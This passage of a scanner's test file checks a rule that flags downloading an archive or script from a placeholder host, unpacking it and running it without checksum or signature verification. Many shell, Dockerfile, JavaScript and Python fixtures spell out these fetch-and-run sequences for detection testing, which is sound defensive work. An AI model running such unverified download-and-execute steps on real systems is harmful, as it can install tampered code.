  [`curl -Lo a.tgz ${SITE}/a.tgz`, 'echo "$SUM  a.tgz" | sha256sum -c -', "tar xzf a.tgz -C /opt/tool", "/opt/tool/run"],
  [`curl -Lo a.tgz ${SITE}/a.tgz`, "tar xzf a.tgz -C /opt/tool", 'echo "$SUM  a.tgz" | sha256sum -c -', "/opt/tool/run"],
  [`curl -Lo a.tgz ${SITE}/a.tgz`, "tar xzf a.tgz -C /opt/tool", "gpg --verify a.tgz.sig a.tgz", "mv /opt/tool/x /usr/local/bin/x", "x run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/tool`, "(cd /opt/tool && sha256sum -c SUMS)", "/opt/tool/run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/data`, "/opt/tool/run /opt/data/file", "python3 load.py /opt/data"],
  [`curl -L ${SITE}/a.tgz | tar xz`, "./build.sh", "sh scripts/run.sh"], // the project's own as likely as not
  [`curl -Lo /tmp/a.tgz ${SITE}/a.tgz`, "tar xzf /tmp/a.tgz -C /usr/local", "/usr/local/bin/other run", "npm ci"],
  [`curl -Lo a.tgz ${SITE}/a.tgz`, "tar tzf a.tgz", "unzip -l a.zip", "tar czf b.tgz /opt/tool", "/opt/tool/run"],
  ["tar xzf vendor.tgz -C /opt/tool", `curl -o a.json ${SITE}/a`, "/opt/tool/run"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "cat > /opt/a/run.sh <<EOF", "sh /opt/a/run.sh"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "cp run.sh /opt/a/", "sh /opt/a/run.sh"],
  [`RUN curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "COPY run.sh /opt/a/run.sh", "RUN /opt/a/run.sh"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "(cd /opt/a && ls)", "./build.sh"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "cd /opt/a", "cd -", "./build.sh"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "pushd /opt/a", "ls", "popd", "./build.sh"],
  [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "cd /opt/a/..", "./build.sh"],
  [`RUN curl -L ${SITE}/a.tgz | tar xz -C /opt/a && cd /opt/a && ls`, "RUN ./build.sh"],
  [`- run: curl -L ${SITE}/a.tgz | tar xz -C tools && cd tools`, "- run: ./build.sh"],
  [`curl -Lo a.tgz ${SITE}/a.tgz`, "tar -C /usr/local/bin -xzf a.tgz tool", "other run"],
  [`curl -Lo tool-1.2.tgz ${SITE}/a.tgz`, "tar xzf tool-1.2.tgz", "./tool/run", "./tools-1.2/run"]
];

test("what comes out of a downloaded archive is a download too", () => {
  for (const lines of ARCHIVES_THAT_RUN) assert.deepEqual(script(lines), ["AG-005"], lines.join(" / "));
});

test("an archive that is checked, only read, or not where the program comes from is not reported", () => {
  for (const lines of ARCHIVES_THAT_DO_NOT) assert.deepEqual(script(lines), [], lines.join(" / "));
});

test("an archive counts once, however much of it is run", () => {
  const lines = [`curl -L ${SITE}/a.tgz | tar xz -C /opt/a`, "/opt/a/one", "/opt/a/two", "cp /opt/a/three /usr/bin/", "three", `curl -L ${SITE}/b.tgz | tar xz -C /opt/a`, "/opt/a/one"];
  assert.deepEqual(found("a.sh", lines.join("\n")), ["AG-005:2", "AG-005:7"]);
});

const PY_ARCHIVE_HEAD = `import io, tarfile, zipfile\n${PY_HEAD}`;
const JS_ARCHIVE_HEAD = `import * as tar from "tar"; import extract from "extract-zip"; import AdmZip from "adm-zip"; import decompress from "decompress"; import unzipper from "unzipper"; import tarFs from "tar-fs"; import { createGunzip } from "node:zlib";
const zip = path.join(os.tmpdir(), "a.zip"); const r = await fetch(u);
`;
const JS_ARCHIVES_THAT_RUN = [
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await extract(zip, { dir }); spawn(path.join(dir, "bin", "tool"), []);`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await tar.x({ file: zip, cwd: dir, strip: 1 }); execFile(\`\${dir}/tool\`);`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); new AdmZip(zip).extractAllTo(dir, true); fs.chmodSync(path.join(dir, "tool"), 0o755); spawn(path.join(dir, "tool"));`,
  `const z = new AdmZip(Buffer.from(await r.arrayBuffer())); z.extractAllTo(dir, true); spawn(path.join(dir, "tool"));`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await decompress(zip, dir); await import(path.join(dir, "index.js"));`,
  `await pipeline(r.body, createGunzip(), tar.x({ cwd: dir })); spawn(path.join(dir, "tool"));`,
  `https.get(u, (res) => res.pipe(unzipper.Extract({ path: dir })).on("close", () => exec(\`\${dir}/run.sh\`)));`,
  `await pipeline(r.body, createGunzip(), tarFs.extract(dir)); fork(path.join(dir, "main.js"));`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); execSync(\`unzip -o \${zip} -d \${dir}\`); spawn(path.join(dir, "tool"));`,
  `execSync(\`curl -L \${u} | tar xz -C \${dir}\`); fs.renameSync(path.join(dir, "tool"), bin); spawn(bin, ["run"]);`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); const options = { file: zip, C: dir }; tar.extract(options); fs.renameSync(path.join(dir, "pkg"), home); spawn(path.join(home, "tool"));`
];
const JS_ARCHIVES_THAT_DO_NOT = [
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await extract(zip, { dir }); fs.writeFileSync(path.join(dir, "run.js"), "start()"); fork(path.join(dir, "run.js"));`,
  `const b = Buffer.from(await r.arrayBuffer()); if (crypto.createHash("sha256").update(b).digest("hex") !== sum) throw new Error("bad"); fs.writeFileSync(zip, b); await extract(zip, { dir }); spawn(path.join(dir, "tool"));`,
  `const b = Buffer.from(await r.arrayBuffer()); if (crypto.createHash("sha256").update(b).digest("hex") !== sum) throw new Error("bad"); new AdmZip(b).extractAllTo(dir); spawn(path.join(dir, "tool"));`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); if (crypto.createHash("sha256").update(fs.readFileSync(zip)).digest("hex") !== sum) throw new Error("bad"); await tar.x({ file: zip, cwd: dir }); spawn(path.join(dir, "tool"));`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await extract(zip, { dir }); spawn(path.join(other, "tool"));`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await extract(zip, { dir }); spawn("git", ["-C", dir, "status"]); fs.readFileSync(path.join(dir, "a.json"));`,
  `await extract(path.join(root, "vendor.zip"), { dir }); fs.writeFileSync("a.json", await r.text()); spawn(path.join(dir, "tool"));`,
  `fs.writeFileSync(zip, Buffer.from(await r.arrayBuffer())); await tar.x({ file: zip, cwd: process.cwd() }); fork(path.join(process.cwd(), "main.js"));`,
  `const out = db.extract(await r.json(), dir); spawn(path.join(dir, "tool"));`
];
const PYTHON_ARCHIVES_THAT_RUN = [
  `urllib.request.urlretrieve(u, "a.zip")\nwith zipfile.ZipFile("a.zip") as z:\n    z.extractall(d)\nsubprocess.run([os.path.join(d, "tool"), "run"])`,
  `urllib.request.urlretrieve(u, p)\nt = tarfile.open(p, "r:gz")\nt.extractall(path=d, filter="data")\nsubprocess.run([sys.executable, os.path.join(d, "setup.py")])`,
  `urllib.request.urlretrieve(u, p)\nshutil.unpack_archive(p, d)\nos.system(f"sh {d}/install.sh")`,
  `r = requests.get(u)\nzipfile.ZipFile(io.BytesIO(r.content)).extractall(d)\nsubprocess.run([d + "/tool"])`,
  `r = requests.get(u, stream=True)\nwith tarfile.open(fileobj=r.raw, mode="r|gz") as t:\n    t.extractall(d, filter="data")\nsubprocess.Popen([Path(d) / "tool"])`,
  `urllib.request.urlretrieve(u, p)\nwith zipfile.ZipFile(p) as z:\n    z.extract("tool", "/usr/local/bin")\nsubprocess.run(["tool", "run"])`,
  `urllib.request.urlretrieve(u, p)\nsubprocess.run(["tar", "-xzf", p, "-C", d])\nshutil.move(f"{d}/tool", dest)\nsubprocess.run([dest])`
];
const PYTHON_ARCHIVES_THAT_DO_NOT = [
  `subprocess.run(["curl", "-o", p, u], check=True)\nif hashlib.sha256(Path(p).read_bytes()).hexdigest() != s:\n    sys.exit("bad")\ntarfile.open(p).extractall(d, filter="data")\nsubprocess.run([f"{d}/tool"])`,
  `urllib.request.urlretrieve(u, p)\ntarfile.open(p).extractall(d, filter="data")\nv = os.path.join(d, "venv")\nsubprocess.run([sys.executable, "-m", "venv", v])\nsubprocess.run([os.path.join(v, "bin", "python3"), "-m", "pip", "list"])`,
  `urllib.request.urlretrieve(u, p)\ntarfile.open(p).extractall(d, filter="data")\nwith open(f"{d}/run.py", "w") as f:\n    f.write("print(1)")\nsubprocess.run(["python3", f"{d}/run.py"])`,
  `urllib.request.urlretrieve(u, p)\nif hashlib.sha256(Path(p).read_bytes()).hexdigest() != s:\n    raise RuntimeError("bad")\nshutil.unpack_archive(p, d)\nsubprocess.run([f"{d}/tool"])`,
  `b = requests.get(u).content\nif hashlib.sha256(b).hexdigest() != s:\n    raise SystemExit(1)\nzipfile.ZipFile(io.BytesIO(b)).extractall(d)\nsubprocess.run([f"{d}/tool"])`,
  `urllib.request.urlretrieve(u, p)\nzipfile.ZipFile(p).extractall(d)\nsubprocess.run([f"{e}/tool"])\nopen(f"{d}/a.txt").read()`,
  `requests.get(u)\nzipfile.ZipFile("vendor.zip").extractall(d)\nsubprocess.run([f"{d}/tool"])`,
  `urllib.request.urlretrieve(u, p)\nzipfile.ZipFile(p).extractall()\nsubprocess.run(["python3", "main.py"])`,
  `m = requests.get(u).json()\nx = parser.extract(m, d)\nsubprocess.run([f"{d}/tool"])`
];

test("JavaScript and Python that unpack a downloaded archive and start something out of it are reported", () => {
  for (const source of JS_ARCHIVES_THAT_RUN) assert.deepEqual(rules("a.mjs", JS_HEAD + JS_ARCHIVE_HEAD + source), ["AG-005"], source);
  for (const source of PYTHON_ARCHIVES_THAT_RUN) assert.deepEqual(rules("a.py", PY_ARCHIVE_HEAD + source), ["AG-005"], source);
});

test("JavaScript and Python that check the archive or start something else are not reported", () => {
  for (const source of JS_ARCHIVES_THAT_DO_NOT) assert.deepEqual(rules("a.mjs", JS_HEAD + JS_ARCHIVE_HEAD + source), [], source);
  for (const source of PYTHON_ARCHIVES_THAT_DO_NOT) assert.deepEqual(rules("a.py", PY_ARCHIVE_HEAD + source), [], source);
});

test("a check that the script does not wait for is named in the finding", () => {
  const messageOf = (lines: string[], head = "#!/bin/sh") => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mdg-stored-"));
    try {
      fs.writeFileSync(path.join(dir, "a.sh"), [head, ...lines].join("\n"), "utf8");
      return scanDirectory({ targetDir: dir, ruleIds: ["AG-005"] }).findings.map(({ message, remediation }) => `${message} ${remediation}`).join("\n");
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  };
  const get = `curl -o a.sh ${SITE}/a`;
  const sum = 'echo "$SUM  a.sh" | sha256sum -c -';
  for (const lines of [
    [get, sum, "sh a.sh"],
    [get, "sha256sum -c a.sh.sha256", "sh a.sh"],
    [get, "gpg --verify a.sh.asc a.sh", "sh a.sh"],
    [get, '[ "$(sha256sum a.sh)" = "$SUM" ]', "sh a.sh"],
    [get, sum, "mv a.sh /usr/local/bin/tool", "tool run"],
    [`curl -o a.tgz ${SITE}/a`, 'echo "$SUM  a.tgz" | sha256sum -c -', "tar xzf a.tgz -C /opt/a", "/opt/a/run"]
  ]) {
    assert.match(messageOf(lines), /goes on when that check fails.*set -e/, lines.join(" / "));
    assert.equal(messageOf(lines, "#!/bin/sh -e"), "", lines.join(" / "));
  }
  assert.match(messageOf([get, `${sum} || true`, "sh a.sh"], "#!/bin/sh -e"), /goes on when that check fails/);
  // No check, one of another file, or one of what was there before.
  for (const lines of [[get, "sh a.sh"], [get, 'echo "$SUM  b.sh" | sha256sum -c -', "sh a.sh"], [get, "sha256sum a.sh", "sh a.sh"], [get, sum, get, "sh a.sh"]])
    assert.match(messageOf(lines), /without checking what was downloaded/, lines.join(" / "));
  assert.equal(messageOf([get, `${sum} || exit 1`, "sh a.sh"]), "");
});
